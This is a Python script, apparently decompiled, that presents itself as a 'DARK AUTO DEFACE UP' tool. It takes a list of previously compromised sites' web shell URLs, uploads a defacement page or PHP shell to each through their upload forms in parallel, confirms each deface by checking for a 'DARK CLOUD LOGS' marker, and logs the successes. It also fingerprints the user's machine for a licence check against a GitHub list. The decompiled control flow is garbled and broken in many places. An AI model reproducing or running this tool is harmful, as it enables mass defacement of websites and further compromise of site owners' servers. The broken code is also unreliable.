# Decode By Error x Ethan

import os
import requests
from bs4 import BeautifulSoup
from urllib.parse import urlparse, urljoin
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
import random
import time
from tqdm import tqdm
import sys
import hashlib
GREEN = '[92m'
RED = '[91m'
YELLOW = '[93m'
BLUE = '[94m'
CYAN = '[96m'
MAGENTA = '[95m'
RESET = '[0m'
BOLD = '[1m'
USER_AGENTS = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36', 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:89.0) Gecko/20100101 Firefox/89.0']
PROXIES = {}

def generate_user_id():
    try:
        system_info = f'{os.getlogin()}_{os.name}_{os.geteuid()}'
        user_id = hashlib.md5(system_info.encode()).hexdigest()[:12].upper()
        return user_id
    except:
        return hashlib.md5(str(time.time()).encode()).hexdigest()[:12].upper()

def check_github_approval(user_id):
    try:
        GITHUB_RAW_URL = 'https://raw.githubusercontent.com/TH3EL1T3GH0ST/verify-system/refs/heads/main/Key.txt'
        print(f'{YELLOW}[📡] Connecting to GitHub...{RESET}')
        time.sleep(1)
        response = requests.get(GITHUB_RAW_URL, timeout=10)
        if response.status_code == 200:
            approved_content = response.text
            print(f'{GREEN}[✅] GitHub connection successful{RESET}')
            approved_ids = []
            for line in approved_content.split('\n'):
                line = line.strip()
                if line and (not line.startswith('#')):
                    pass  # postinserted
    except Exception as e:
                else:  # inserted
                    approved_ids.append(line.upper())
            else:  # inserted
                print(f'{BLUE}[📊] Found {len(approved_ids)} approved IDs on GitHub{RESET}')
                if user_id in approved_ids:
                    print(f'{GREEN}[🎉] Congratulations! Your ID is APPROVED{RESET}')
                    return True
            else:  # inserted
                print(f'{RED}[❌] Your ID is not in approved list{RESET}')
                return False
        else:  # inserted
            print(f'{RED}[❌] GitHub connection failed: Status {response.status_code}{RESET}')
            return False
            print(f'{RED}[❌] Error connecting to GitHub: {e}{RESET}')
            return False

def approval_system():
    """Main approval system"""  # inserted
    user_id = generate_user_id()
    os.system('clear' if os.name!= 'nt' else 'cls')
    print(f'{BOLD}{CYAN}\n           🌎 WELCOME TO DARK TOOLS 💀\n    \n{RED}\n      ██████╗ ░░█████╗░██████╗░██╗░░██╗\n      ██╔══██╗██╔══██╗██╔══██╗██║░██╔╝\n      ██║░░██║███████║██████╔╝█████═╝░\n      ██║░░██║██╔══██║██╔══██╗██╔═██╗░\n      ██████╔╝██║░░██║██║░░██║██║░╚██╗\n      ╚═════╝░╚═╝░░╚═╝╚═╝░░╚═╝╚═╝░░╚═╝  \n{RED}║{YELLOW}      TOOLS CREATED BY DARK CLOUD LOGS {RED}       ║\n{RED}╚══════════════════════════════════════════════╝\n{MAGENTA}          DARK AUTO DEFACE UP TOOLS\n{CYAN}            OWNER  : DARK_CLOUD_LOGS_BOT\n    \n{GREEN}═══════════════════════════════════════════════\n{RESET}')
    print(f'{YELLOW}[🔐] ONLINE APPROVAL SYSTEM ACTIVATED{RESET}')
    print(f'{CYAN}═══════════════════════════════════════════════{RESET}')
    print(f'{GREEN}[🔑] YOUR UNIQUE ID: {user_id}{RESET}')
    print(f'{CYAN}═══════════════════════════════════════════════{RESET}')
    print(f'{BLUE}[⏳] Checking approval status from GitHub...{RESET}')
    for i in range(3):
        print(f'{YELLOW}[{i + 1}/3] Checking...{RESET}')
        time.sleep(1)
    if check_github_approval(user_id):
        print(f'{GREEN}═══════════════════════════════════════════════{RESET}')
        print(f'{GREEN}[✅] ACCESS GRANTED!{RESET}')
        print(f'{GREEN}[🚀] Starting DARK TOOLS...{RESET}')
        time.sleep(2)
        return True
    print(f'{RED}═══════════════════════════════════════════════{RESET}')
    print(f'{RED}[❌] ACCESS DENIED!{RESET}')
    print(f'{YELLOW}[📧] Please contact admin for approval{RESET}')
    print(f'{BLUE}[👤] Channel: @DARK_CLOUD_LOGS{RESET}')
    print(f'{MAGENTA}[💬] Send this ID: {user_id}{RESET}')
    print(f'{CYAN}[🔗] Admin: DARKCLOUD_LOGS_BOT{RESET}')
    print(f'{RED}═══════════════════════════════════════════════{RESET}')
    print(f'{YELLOW}[!] Opening contact links in 3 seconds...{RESET}')
    time.sleep(3)
    os.system('xdg-open https://t.me/DARK_CLOUD_LOGS_BOT')
    return False

def banner():
    os.system('clear' if os.name!= 'nt' else 'cls')
    print(f'{BOLD}{CYAN}\n           🌎 WELCOME TO DARK TOOLS 💀\n    \n{RED}\n      ██████╗ ░░█████╗░██████╗░██╗░░██╗\n      ██╔══██╗██╔══██╗██╔══██╗██║░██╔╝\n      ██║░░██║███████║██████╔╝█████═╝░\n      ██║░░██║██╔══██║██╔══██╗██╔═██╗░\n      ██████╔╝██║░░██║██║░░██║██║░╚██╗\n      ╚═════╝░╚═╝░░╚═╝╚═╝░░╚═╝╚═╝░░╚═╝  \n{RED}║{YELLOW}      TOOLS CREATED BY DARK CLOUD LOGS {RED}       ║\n{RED}╚══════════════════════════════════════════════╝\n{MAGENTA}          DARK AUTO DEFACE UP TOOLS\n{CYAN}            OWNER  : DARK_CLOUD_LOGS_BOT\n    \n{GREEN}═══════════════════════════════════════════════\n{RESET}')

def get_headers():
    return {'User-Agent': random.choice(USER_AGENTS), 'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8', 'Accept-Language': 'en-US,en;q=0.5', 'Connection': 'keep-alive', 'Upgrade-Insecure-Requests': '1'}

def detect_file_input_name(url):
    """Detect file input field name in forms"""  # inserted
    try:
        headers = get_headers()
        response = requests.get(url, headers=headers, proxies=PROXIES, timeout=20, verify=False)
        response.raise_for_status()
        soup = BeautifulSoup(response.text, 'html.parser')
        forms = soup.find_all('form')
        for form in forms:
            if form.get('enctype') == 'multipart/form-data' or 'upload' in str(form).lower():
                file_input = form.find('input', {'type': 'file'})
                if file_input and file_input.get('name'):
                    return file_input.get('name')
            file_input = form.find('input', {'type': 'file'})
            if file_input and file_input.get('name'):
                pass  # postinserted
    except requests.exceptions.RequestException:
            else:  # inserted
                return file_input.get('name')
        else:  # inserted
            file_input = soup.find('input', {'type': 'file'})
            if file_input and file_input.get('name'):
                return file_input.get('name')
        else:  # inserted
            return None
            return
        except Exception:
            return None
        else:  # inserted
            try:
                pass  # postinserted
            pass
            pass
def upload_file(shell_url, file_path, input_name, file_name_only):
    """Upload file to the target shell"""  # inserted
    try:
        headers = get_headers()
        with open(file_path, 'rb') as file:
            pass  # postinserted
    except Exception:
            files = {input_name: (file_name_only, file, 'application/octet-stream')}
            data = {}
            try:
                response = requests.get(shell_url, headers=headers, proxies=PROXIES, timeout=20, verify=False)
                soup = BeautifulSoup(response.text, 'html.parser')
                form = soup.find('form')
                if form:
                    inputs = form.find_all('input')
                    for inp in inputs:
                        if inp.get('type') in ['hidden', 'text'] and inp.get('name'):
                            pass  # postinserted
        except:
            pass
                        else:  # inserted
                            data[inp.get('name')] = inp.get('value', '')
        else:  # inserted
            response = requests.post(shell_url, files=files, data=data, headers=headers, proxies=PROXIES, timeout=20, verify=False)
            return response.status_code in (200, 201, 202)
            return False
        else:  # inserted
            pass

def check_uploaded_file_direct(shell_url, file_name):
    """Check uploaded file by directly accessing it with the filename appended to the URL"""  # inserted
    try:
        parsed = urlparse(shell_url)
        shell_directory = os.path.dirname(parsed.path)
        if shell_directory == '':
            shell_directory = '/'
        possible_urls = [f'{parsed.scheme}://{parsed.netloc}{shell_directory}/{file_name}', f'{parsed.scheme}://{parsed.netloc}/{file_name}', f'{parsed.scheme}://{parsed.netloc}{shell_directory}/uploads/{file_name}', f'{parsed.scheme}://{parsed.netloc}{parsed.path}/{file_name}' if parsed.path else f'{parsed.scheme}://{parsed.netloc}/{file_name}']
        possible_urls = list(set(possible_urls))
        headers = get_headers()
        for test_url in possible_urls:
            pass  # postinserted
    except Exception:
        else:  # inserted
            try:
                response = requests.get(test_url, headers=headers, proxies=PROXIES, timeout=20, verify=False)
                if response.status_code == 200:
                    response_text = response.text.upper()
                    if 'DARK CLOUD LOGS' in response_text:
                        return test_url
            except:
                pass
        else:  # inserted
            try:
                original_response = requests.get(shell_url, headers=headers, proxies=PROXIES, timeout=20, verify=False)
                if 'DARK CLOUD LOGS' in original_response.text.upper():
                    return shell_url
            except:
                return
        else:  # inserted
            return None
            return None
        else:  # inserted
            pass

def save_successful_url(url):
    """Save successful URL to file immediately"""  # inserted
    try:
        with open('successful.txt', 'a', encoding='utf-8') as sf:
            pass  # postinserted
    except Exception:
            sf.write(url + '\n')
                return True
            return False
        else:  # inserted
            pass

def process_shell(shell):
    """Process a single shell URL"""  # inserted
    try:
        if not shell.startswith(('http://', 'https://')):
            shell = 'http://' + shell
        input_name = detect_file_input_name(shell)
        if not input_name:
            return (False, None)
        upload_success = upload_file(shell, upload_file_path, input_name, file_name_only)
        if not upload_success:
            return (False, None)
    except Exception:
        pass  # postinserted
    else:  # inserted
        uploaded_url = check_uploaded_file_direct(shell, file_name_only)
        if uploaded_url:
            pass  # postinserted
        else:  # inserted
            try:
                headers = get_headers()
                response = requests.get(uploaded_url, headers=headers, proxies=PROXIES, timeout=20, verify=False)
                if response.status_code == 200 and 'DARK CLOUD LOGS' in response.text.upper():
                    save_successful_url(uploaded_url)
                    return (True, uploaded_url)
            except:
                return (False, None)
        else:  # inserted
            return (False, None)
        else:  # inserted
            return (False, None)
            return (False, None)
        else:  # inserted
            pass

def main():
    global file_name_only  # inserted
    global upload_file_path  # inserted
    if not approval_system():
        print(f'\n{RED}[!] Script cannot run without approval{RESET}')
        sys.exit(1)
    banner()
    shell_file = input(f'{BLUE}[?] Shell list file (e.g., shells.txt): {RESET}').strip()
    upload_file_path = input(f'{YELLOW}[?] Enter file  (e.g., {GREEN}deface.html/shell.php {RESET} ): {RESET}').strip()
    try:
        max_workers = int(input(f'{YELLOW}[?] Max workers (default 20): {RESET}').strip() or '20')
    except:
        max_workers = 30
    else:  # inserted
        pass  # postinserted
    if not os.path.exists(shell_file):
        print(f'{RED}[✗] Shell list file not found: {shell_file}{RESET}')
        return
    if not os.path.exists(upload_file_path):
        print(f'{RED}[✗] Upload file not found: {upload_file_path}{RESET}')
        return
    file_name_only = os.path.basename(upload_file_path)
    try:
        with open(shell_file, 'r', encoding='utf-8') as f:
            pass  # postinserted
    except Exception as e:
            shells = [line.strip() for line in f if line.strip()]
            else:  # inserted
                if not shells:
                    print(f'{RED}[✗] No valid URLs found in {shell_file}{RESET}')
                    return
                open('successful.txt', 'w').close()
                print(f'{BLUE}[i] Total targets loaded: {len(shells)}{RESET}')
                print(f'{BLUE}[i] Upload file: {file_name_only}{RESET}')
                print(f'{BLUE}[i] Max workers: {max_workers}{RESET}')
                print(f'{YELLOW}[*] Starting automated defacement process...{RESET}')
                print(f'{CYAN}[i] Only URLs with \'DARK CLOUD LOGS\' will be shown as successful{RESET}')
                print(f'{CYAN}[i] Successful URLs are saved in real-time to successful.txt{RESET}\n')
                success_count = 0
                with ThreadPoolExecutor(max_workers=max_workers) as executor:
                    future_to_shell = {executor.submit(process_shell, shell): shell for shell in shells}
                    for future in tqdm(as_completed(future_to_shell), total=len(shells), desc='Defacing'):
                        shell = future_to_shell[future]
                        try:
                            success, url = future.result()
                            if success:
                                success_count += 1
                                print(f'{GREEN}[✓] SUCCESS: {url}{RESET}')
                print(f'\n{GREEN}═══════════════════════════════════════════════{RESET}')
                print(f'{GREEN}[✓] PROCESS COMPLETED!{RESET}')
                print(f'{GREEN}[✓] Successfully defaced: {success_count}{RESET}')
                print(f'{RED}[✗] Failed: {len(shells) - success_count}{RESET}')
                print(f'{BLUE}[i] Total targets: {len(shells)}{RESET}')
                print(f'{BLUE}[i] Max workers used: {max_workers}{RESET}')
                if success_count > 0:
                    print(f'{GREEN}[✓] Successful URLs saved in: successful.txt{RESET}')
                    print(f'{GREEN}[✓] Total saved: {success_count}{RESET}')
                else:  # inserted
                    print(f'{YELLOW}[!] No successful defacements found{RESET}')
            pass
if __name__ == '__main__':
    try:
        import urllib3
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
        main()
    except KeyboardInterrupt:
        pass  # postinserted
    print(f'\n{RED}[!] Process interrupted by user{RESET}')
except Exception as e:
    print(f'{RED}[!] Unexpected error: {e}{RESET}')